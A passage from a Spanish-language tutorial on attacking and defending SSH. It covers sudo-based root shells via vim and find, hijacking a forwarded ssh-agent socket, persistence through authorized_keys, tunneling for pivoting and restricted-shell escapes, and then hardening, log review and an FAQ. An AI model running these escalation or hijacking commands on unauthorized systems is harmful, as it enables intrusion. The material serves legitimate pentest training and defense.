3aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTU0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBSb290PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNTgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5Fc2UgcHJvZ3JhbWEgYWJyZSB1bmEgc2hlbGw8L3RleHQ+Cjwvc3ZnPgo=)

Ya dentro, pregunta a sudo qué puedes ejecutar:

```bash
sudo -l

# Si vim está permitido sin contraseña
sudo vim -c ':!/bin/bash'

# Si find está permitido sin contraseña
sudo find /etc/passwd -exec /bin/bash \;
```

Tanto `vim` como `find` pueden lanzar otros programas. Si sudo los ejecuta como root, también la shell que abren es de root: `id` tiene que responder `uid=0(root)`.

### Claves débiles y certificados

Un error de OpenSSL en Debian (CVE-2008-0166) producía claves predecibles: son pocas y están recogidas en archivos públicos. Si en un `authorized_keys` antiguo encuentras una, la privada correspondiente ya se descarga lista. Afecta a sistemas muy viejos y equipos que nunca se actualizaron.

Algunas empresas, en cambio, usan los **certificados SSH**: una clave firmada por una autoridad interna, válida para ciertos usuarios. Si encuentras uno, lee para quién vale:

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

La entrada `Principals` enumera los usuarios con los que puedes entrar, `Valid` la caducidad. Quien robe la clave de la autoridad puede firmarse un certificado para cualquiera.

## Las vulnerabilidades de SSH que hay que comprobar

Los fallos que permiten entrar sin credenciales son raros. Reconócelos por la versión y por el programa, porque «SSH» no es solo OpenSSH:

| Fallo | Afecta a | Qué permite |
| --- | --- | --- |
| CVE-2024-6387 (regreSSHion) | OpenSSH de 8.5p1 a 9.7p1, no en OpenBSD | Ejecución de código como root sin login; depende de acertar el momento exacto y necesita muchísimos intentos |
| CVE-2024-3094 (xz) | xz 5.6.0 y 5.6.1, los archivos publicados | Una puerta trasera insertada en la biblioteca `liblzma` |
| CVE-2025-32433 | Servidor SSH de Erlang/OTP anterior a `27.3.3`, `26.2.5.11` y `25.3.2.20` | Comandos sin credenciales |
| CVE-2018-10933 | `libssh` anterior a 0.7.6 y 0.8.4 | Acceso sin autenticarse |
| CVE-2023-48795 (Terrapin) | OpenSSH anterior a 9.6 y otros | Quien está en medio elimina mensajes al inicio; impacto práctico bajo |
| CVE-2023-38408 | `ssh-agent` anterior a 9.3p2 | Código en el PC de quien reenvía el agente a un servidor hostil |

`libssh` y Erlang no son OpenSSH: se reconocen por el banner. En una prueba real regreSSHion se notifica basándose en la versión del paquete; probarlo en un servidor en producción ocupa conexiones y puede dejar fuera a los administradores.

## Túneles SSH y port forwarding: llegar a servicios internos

Una sesión SSH puede transportar otro tráfico: es el **port forwarding**, el reenvío de un puerto. Para quien administra es cómodo; para quien ataca es pivoting (usar una máquina comprometida para llegar a las demás).

| Opción | Dónde se abre el puerto | Cuándo sirve |
| --- | --- | --- |
| `-L` | En tu PC | Un servicio concreto que solo el servidor ve |
| `-R` | En el servidor | Que quien llega al servidor pueda acceder a tu PC |
| `-D` | En tu PC, como proxy SOCKS | Toda la red interna |
| `-J` | En ninguna parte | Pasar por un servidor puente para llegar a otro |

```bash
# Local: el panel web del puerto 8080 del servidor se abre en tu PC
ssh -N -L 8080:localhost:8080 user@server

# Remoto: el puerto 9000 del servidor llega al 22 de tu PC
ssh -N -R 9000:localhost:22 user@server

# Dinámico: proxy SOCKS en el puerto 1080
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# Salto: a través del primer servidor hasta el segundo
ssh -J user@bastion user@internal
```

`-N` no abre la terminal, `-f` lo manda a segundo plano. Con `-L`, `localhost` se interpreta desde el servidor, no desde tu PC: es el error más común. Por el [proxy](/es/articulos/proxy/) SOCKS solo pasan conexiones TCP completas, así que con Nmap hacen falta `-sT` y `-Pn`, y el escaneo es lento. El puerto abierto con `-R` responde solo desde el propio servidor, salvo que quien lo gestiona haya activado `GatewayPorts`.

Existe también una VPN real con `-w`, pero hace falta `PermitTunnel` en el servidor, que por defecto está desactivado.

### SSHFS: abrir una carpeta remota como si fuera tuya

**SSHFS** conecta una carpeta del servidor con una carpeta de tu ordenador, pasando por SSH. En el servidor no instalas nada: basta con que acepte SFTP.

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# Cuando termines
fusermount3 -u ~/mnt
```

En una prueba autorizada es útil para buscar contraseñas y claves con las herramientas de tu PC. Si defiendes, recuerda que un usuario limitado a SFTP puede leer igualmente todo lo que los permisos le dejan ver.

### Un usuario «solo SFTP» puede abrir túneles

Muchos servidores dan a los clientes un usuario que solo puede transferir archivos, con `ForceCommand internal-sftp`. En nuestro laboratorio un comando normal es rechazado:

```text
This service allows sftp connections only.
```

Sin embargo, con el mismo usuario `ssh -N -L 9000:localhost:8080 user@server` abrió el panel interno. `ForceCommand` bloquea los comandos, no los túneles. Cuando en una prueba encuentres credenciales «inútiles» porque son solo SFTP, prueba esto antes de descartarlas.

### Salir de una shell limitada

A veces entras y solo puedes usar unos pocos comandos, porque el usuario tiene una shell restringida. Pide otra en el momento de conectarte:

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

La segunda opción evita los archivos de inicio, donde suele estar el bloqueo. No funciona si el límite lo impone el servidor con `ForceCommand`.

## Robar la sesión: agente, claves añadidas y Kerberos

El agente SSH mantiene en memoria las claves ya abiertas. Con `ssh -A` un administrador lo lleva consigo al servidor para saltar al siguiente. Quien es root en ese servidor puede usarlo mientras la sesión siga abierta, sin ver nunca la clave:

```bash
# Como root en el servidor comprometido
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l` lista las claves cargadas. La última línea entra en otra máquina con la identidad del administrador. Las versiones nuevas pueden poner el archivo del agente en `~/.ssh/agent`. Si el administrador usa `-J` en lugar de `-A`, en el servidor intermedio no queda nada que robar.

Para volver más tarde basta una línea más en `~/.ssh/authorized_keys`: tu clave pública. Cambiar la contraseña del usuario no la quita. En una prueba solo se hace si lo prevén los acuerdos, se anota y se elimina al final.

En redes Windows con máquinas Linux unidas al dominio, SSH puede aceptar Kerberos (el sistema de tickets de Active Directory). Con un ticket válido ya no hace falta la contraseña:

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

Hace falta el nombre completo de la máquina, no la dirección IP, y el reloj sincronizado con el controlador de dominio.

## Cómo defender SSH: configuración, comprobaciones y registros

La medida más eficaz es cerrar el acceso con contraseña, que elimina de golpe la fuerza bruta, el spraying y las credenciales de fábrica. Antes comprueba que entras con la clave, y mantén abierta la sesión actual mientras lo pruebas. Luego, en un archivo dentro de `/etc/ssh/sshd_config.d/`:

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

Sustituye `admin deploy` por tus usuarios: quien no esté en la lista se queda fuera. Si usas un segundo factor con código, deja activado `KbdInteractiveAuthentication` y pide ambos con `AuthenticationMethods publickey,keyboard-interactive`.

> **La trampa de Ubuntu.** En la mayoría de las opciones OpenSSH toma el **primer** valor que lee, y los archivos en `sshd_config.d` se leen antes que `sshd_config`. Si ahí dentro hay `PasswordAuthentication yes` (en muchos servidores en la nube lo pone `50-cloud-init.conf`), tu `no` del archivo principal no cuenta. En nuestro laboratorio pasó así.

Por eso no te fíes del archivo: pregunta al servidor qué está usando de verdad.

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

Si la segunda línea responde `passwordauthentication yes`, busca el archivo que se lee antes.

### Cerrar túneles y claves con demasiados permisos

- **Usuarios SFTP**: añade `DisableForwarding yes` junto a `ForceCommand internal-sftp`, así desaparecen también los túneles.
- **Claves de los scripts**: delante de la clave, en `authorized_keys`, escribe `restrict` y el comando permitido, por ejemplo `command="/usr/local/bin/backup.sh",restrict`. Quien la robe solo podrá lanzar eso: en el laboratorio también el túnel fue rechazado.
- **Agente**: usa `-J` en lugar de `-A` y pon `AllowAgentForwarding no` donde no hace falta.
- **Túneles para los demás**: `AllowTcpForwarding no` ayuda poco si el usuario tiene una shell, porque puede traerse un programa propio.

### Qué mirar en los registros

En Ubuntu los mensajes llegan al registro del sistema:

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **Muchos `Failed password` y luego un `Accepted`** desde la misma dirección: puede ser un ataque de fuerza bruta que ha tenido éxito, o un usuario que se equivocó al escribir. Mira dirección, hora y cantidad, y hasta que lo descartes trata la cuenta como comprometida.
- **`Accepted publickey` con una huella que no conoces**: compárala con `ssh-keygen -l -f` de las claves autorizadas. Una de más es una puerta dejada abierta.
- **Una sola dirección contra muchos usuarios**: es spraying, y los bloqueos por cuenta individual no lo detienen.

Fail2ban lee estos mensajes y bloquea a quien insiste. Es útil en servidores que deben aceptar contraseñas o que tienen un OpenSSH sin PerSourcePenalties. Cambiar SSH a otro puerto reduce el ruido de los bots, pero un escaneo completo lo vuelve a encontrar: tómalo como una forma de tener los registros más limpios, no como una defensa. Mejor que el 22 solo sea accesible desde la VPN o desde direcciones conocidas.

## Preguntas frecuentes sobre SSH

### ¿Cuál es el puerto predeterminado de SSH?

El 22, en TCP. El 2222 es la opción más común cuando se cambia: se suele usar `ssh -p 2222 user@server`. Si un puerto distinto responde con `SSH-2.0`, también ahí hay SSH.

### ¿Qué programa de SSH es bueno para Windows?

El que ya viene incluido: abre PowerShell y escribe `ssh`. PuTTY y Bitvise sirven si prefieres ventanas o quieres guardar conexiones con un clic. PuTTY usa un formato de claves propio, con extensión `.ppk`.

### ¿Cómo copio un archivo con SSH?

Con `scp`: primero el archivo, luego el destino, como en `scp report.txt user@TARGET_IP:/tmp/`. Para una carpeta añade `-r`. SFTP hace lo mismo de forma interactiva y usa el mismo puerto y las mismas credenciales.

### ¿Se puede usar SSH desde el teléfono?

Sí, con una app que haga de cliente. En Android está Termux: instalas el paquete `openssh` y escribes `ssh user@server`, igual que en el ordenador. En iPhone y iPad hace falta una app con cliente SSH. Lo contrario, entrar en un iPhone con SSH, Apple no lo contempla: solo funciona en teléfonos con jailbreak (las protecciones de iOS eliminadas).

### ¿Por qué recibo «Permission denied (publickey)»?

El servidor solo acepta claves y ninguna de las tuyas sirve. Revisa el nombre de usuario, la clave indicada con `-i` y los permisos de `authorized_keys`. Con `ssh -v user@server` ves qué claves está probando el cliente.

### ¿Por qué recibo «Connection refused»?

Se llega al servidor, pero en ese puerto no responde nadie: SSH está apagado, escucha en otro puerto o un cortafuegos rechaza. En el servidor comprueba con `sudo systemctl status ssh.service`, luego vuelve a probar con el puerto correcto y `-p`. Si en cambio el comando se queda parado hasta que se agota el tiempo de espera, lo habitual es que un cortafuegos descarte los paquetes o que la dirección sea errónea.

### ¿SSH es seguro si el puerto 22 está en Internet?

El riesgo baja mucho si solo acepta claves, está actualizado y root no puede entrar, pero un servicio expuesto sigue siendo un objetivo. Si puedes, haz que solo se pueda acceder a él por VPN. Con las contraseñas activadas recibirá intentos automáticos sin parar, y basta una cuenta débil para perder el servidor.

## Fuentes

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
